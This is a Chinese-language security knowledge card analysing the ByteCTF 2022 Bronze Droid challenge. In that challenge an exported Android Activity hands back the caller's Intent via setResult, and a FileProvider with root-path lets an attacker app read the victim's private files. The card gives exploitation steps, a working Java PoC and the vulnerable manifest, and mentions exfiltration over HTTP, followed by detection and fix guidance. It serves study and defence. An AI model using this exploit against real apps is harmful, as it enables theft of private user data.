---
id: mobile-android-exported-activity-setresult-fileprovider-grant-uri-private-file-read
title: Android 导出 Activity setResult 回传 Intent：FileProvider grantUriPermissions + root-path 借授权读取受害者私有文件
type: scenario
domain: mobile
path: mobile/android
technique: android-activity-setresult-fileprovider-grant-uri-cross-app-read
aliases:
- setResult 回传 Intent
- ACTION_SHARET_TO_ME 回传
- FileProvider 授权借读
- grantUriPermissions root-path
- startActivityForResult 读私有文件
- Android CTF Bronze Droid
tags:
- android
- intent
- setresult
- fileprovider
- content-provider
- uri-permission
- sandbox
- data-disclosure
- mobile
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V775
  verified_at: '2026-11-14T17:45:30+08:00'
  notes: 已对照原文及全部23图核对：导出 Activity exported=true、setResult(-1,getIntent()) 回传、FileProvider authority=com.bytectf.bronzedroid.fileprovider+grantUriPermissions=true、file_paths.xml root-path path="" 与图5/13/14/15一致；攻击者 PoC 与原文代码一致，图16 回显 flag。已修正文内图号（图13→图16）。查重：与既有转发型卡 mobile-android-intent-redirection-fileprovider-grant-uri-private-file-read 为不同利用链（嵌套 Intent startActivity 转发 vs setResult 结果回传，PoC/触发点不同），保留双卡并在变体节互链。未验证点：AOSP 中 setResult 结果 Intent 携带的 grant flags 授权主体判定未独立复现（原文实机成功）。
---

## 一句话结论

当受害者应用有一个导出 Activity，在收到特定 action 的 Intent 后执行 `setResult(-1, getIntent())` 把它原样回传给调用者时，攻击者应用可以构造一个带 `content://<受害者 FileProvider authority>/root/data/data/<pkg>/files/flag` 且设置 `FLAG_GRANT_READ_URI_PERMISSION|FLAG_GRANT_WRITE_URI_PERMISSION` 的显式 Intent，用 `startActivityForResult` 启动它；受害者应用以自己身份回传结果时，系统按发起方（受害者）的意图把该 content URI 的读权限授予接收结果的攻击者 Activity，攻击者在 `onActivityResult` 里用 `getContentResolver().openInputStream(data.getData())` 读走受害者私有文件（CTF 中为 flag）。与嵌套 Intent 转发不同，本手法利用的是 `setResult` 回传路径上的 URI 授权传递。

## 原理

- **导出 Activity 的回传契约**：受害者 `MainActivity` 声明 `android:exported="true"`，`onCreate` 中取 `getIntent().getAction()`，若等于自定义 action（如 `ACTION_SHARET_TO_ME`）就 `setResult(-1, getIntent())` 并 `finish()`，把调用方传入的整个 Intent 原样作为结果返回。
- **FileProvider 的授权模型**：Manifest 中 `<provider android:name="androidx.core.content.FileProvider" android:authorities="com.bytectf.bronzedroid.fileprovider" android:exported="false" android:grantUriPermissions="true">`，且 `res/xml/file_paths.xml` 为 `<root-path name="root" path=""/>`——FileProvider 把整个文件系统根目录纳入可映射范围，因此 `content://<authority>/root/data/data/<pkg>/files/flag` 这样的私有路径 URI 是合法的。
- **为什么 grant flag 能在回传后生效**：调用 `startActivityForResult` 时 Intent 上的 `FLAG_GRANT_READ_URI_PERMISSION`/`FLAG_GRANT_WRITE_URI_PERMISSION` 会让系统为接收组件授予该 URI 权限；当受害者 Activity 用 `setResult(resultCode, intent)` 把同一个带 flag 的 Intent 回传时，系统处理结果 Intent 会把其中的 URI 授权授予接收结果的攻击者 Activity。授权主体被系统认定为「持有 FileProvider 的受害者应用」（它有资格发放自身 URI 的权限），而不是最初伪造 Intent 的攻击者。
- **读取闭环**：攻击者拿到回传的 Intent 后取其 `data`（content URI），通过 `ContentResolver.openInputStream` 让受害者的 FileProvider 进程（同 UID）代为打开私有文件并回传字节流——绕过的不是文件权限位，而是跨应用 URI 授权。
- **成立三要素**：受害者 Activity 导出且把外部 Intent 原样 `setResult`；FileProvider `grantUriPermissions=true` 且 `file_paths.xml` 的 `root-path`/对应 path 覆盖目标私有文件；攻击者在启动/接收 Intent 时携带 grant flags。

## 触发条件

- 受害者应用存在 `exported="true"` 的 Activity，代码中把外部可控 Intent 直接 `setResult` 回传（或 `startActivity` 转发，见关联卡）。
- 受害者声明了 `grantUriPermissions="true"` 的 FileProvider，且 `file_paths.xml` 使用 `root-path`（`path=""`）或覆盖敏感文件目录。
- 目标文件位于受害者应用私有目录且 provider 进程可读。
- 攻击者应用可安装（CTF 环境由 server.py 自动安装并启动）并能启动该导出 Activity。

## 利用步骤

1. 反编译受害者 APK：在 Manifest 找 exported Activity 与 FileProvider 的 authority、`grantUriPermissions`；查看 `res/xml/file_paths.xml` 是否 `root-path path=""`。
2. 在导出 Activity 的代码中确认 action 判断与 `setResult` 回传逻辑（CTF 中 action 为 `ACTION_SHARET_TO_ME`）。
3. 攻击者 App 构造显式 Intent：`setAction` 填受害者校验的 action，`setClassName(victimPkg, victimActivity)`，`setData(content://<authority>/root/data/data/<victimPkg>/files/flag)`，`addFlags(FLAG_GRANT_READ_URI_PERMISSION | FLAG_GRANT_WRITE_URI_PERMISSION)`。
4. `startActivityForResult(intent, 1)`；受害者 Activity 把同一 Intent `setResult` 回传并 `finish()`。
5. 攻击者 `onActivityResult` 中 `getContentResolver().openInputStream(data.getData())` 读取内容，显示到 TextView 或经 HTTP/Socket 外传。
6. 更换 URI 末尾路径可读取同目录其他文件（databases、shared_prefs 等）。

## PoC

```java
// 攻击者 App：向受害者导出 Activity 发带 grant flag 的 Intent
Intent intent = new Intent();
intent.setAction("ACTION_SHARET_TO_ME");
intent.setClassName("com.bytectf.bronzedroid",
        "com.bytectf.bronzedroid.MainActivity");
intent.setData(Uri.parse("content://com.bytectf.bronzedroid.fileprovider"
        + "/root/data/data/com.bytectf.bronzedroid/files/flag"));
intent.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION
        | Intent.FLAG_GRANT_WRITE_URI_PERMISSION);
startActivityForResult(intent, 1);

// 受害者 Activity（漏洞点）：把外部 Intent 原样回传
protected void onCreate(Bundle savedInstanceState) {
    super.onCreate(savedInstanceState);
    String s = this.getIntent().getAction();
    if (s != null && s.equals("ACTION_SHARET_TO_ME")) {
        this.setResult(-1, this.getIntent());
        this.finish();
    }
}

// 攻击者 onActivityResult：读取回传 Intent 的 content URI
public void onActivityResult(int requestCode, int resultCode, Intent data) {
    InputStreamReader reader = new InputStreamReader(
            getContentResolver().openInputStream(data.getData()));
    char[] buf = new char[1024];
    StringBuffer sb = new StringBuffer();
    while (-1 != reader.read(buf, 0, 1024)) {
        sb.append(String.valueOf(buf));
    }
    // flag 可取到；远程需再经 HTTP/Socket 外传
}
```

```xml
<!-- 受害者 Manifest：导出 Activity + FileProvider -->
<activity android:exported="true" android:name=".MainActivity">
    <intent-filter>
        <action android:name="android.intent.action.MAIN"/>
        <category android:name="android.intent.category.LAUNCHER"/>
    </intent-filter>
</activity>
<provider android:authorities="com.bytectf.bronzedroid.fileprovider"
          android:exported="false" android:grantUriPermissions="true"
          android:name="androidx.core.content.FileProvider">
    <meta-data android:name="android.support.FILE_PROVIDER_PATHS"
               android:resource="@xml/file_paths"/>
</provider>

<!-- res/xml/file_paths.xml：根目录整体纳入共享 -->
<paths>
    <root-path name="root" path=""/>
</paths>
```

## 变体与关联

- 转发型变体：导出组件把外部传入的嵌套 Intent 交给 `startActivity()` 转发（而非 `setResult` 回传），由转发方以自身身份授予 URI 权限，见 [[mobile-android-intent-redirection-fileprovider-grant-uri-private-file-read]]（相同点为 FileProvider grantUriPermissions + root-path + grant flags 读取私有文件；差异点为触发路径与 PoC——本卡是 setResult 结果回传，候选卡是嵌套 Intent 转发）。
- 无 FileProvider 型：若 provider 自身 openFile 实现存在路径穿越/符号链接问题，可直接读文件，见 [[mobile-android-content-provider-path-traversal-file-read-db-download]]。
- CTF 环境对照：ByteCTF 2022 Bronze Droid 的 server.py 会安装受害者 APK、用 root 广播把 flag 写入私有 `files/flag`，再安装并启动攻击者 APK；本地测试图 16 显示攻击者界面回显 flag。
- 边界：FileProvider 的 `file_paths.xml` 若只声明 `files-path` 且限制子目录，则私有根不受影响；Android 高版本对后台 activity 启动与 URI 授权收紧时链路需按版本验证。

## 检测与防御

- 检测：应用内导出 Activity 对外部 Intent 直接 `setResult`/转发；Manifest 中 FileProvider 使用 `root-path` 且 `path=""`；日志/行为上跨应用 content URI 读取私有目录。
- 修复：导出 Activity 校验 intent 的 component/action/data scheme 与 flags，拒绝包含 `content://`、`file://` 与 grant flags 的外部 Intent；若必须回传，重建一个只含业务字段的新 Intent，而不是原样返回 `getIntent()`。
- 加固：FileProvider 的 `file_paths.xml` 只声明必要的子目录（避免 `root-path path=""`）；对敏感目录不启用 `grantUriPermissions`；高版本系统下依赖 URI 授权的收紧行为并做回归测试。
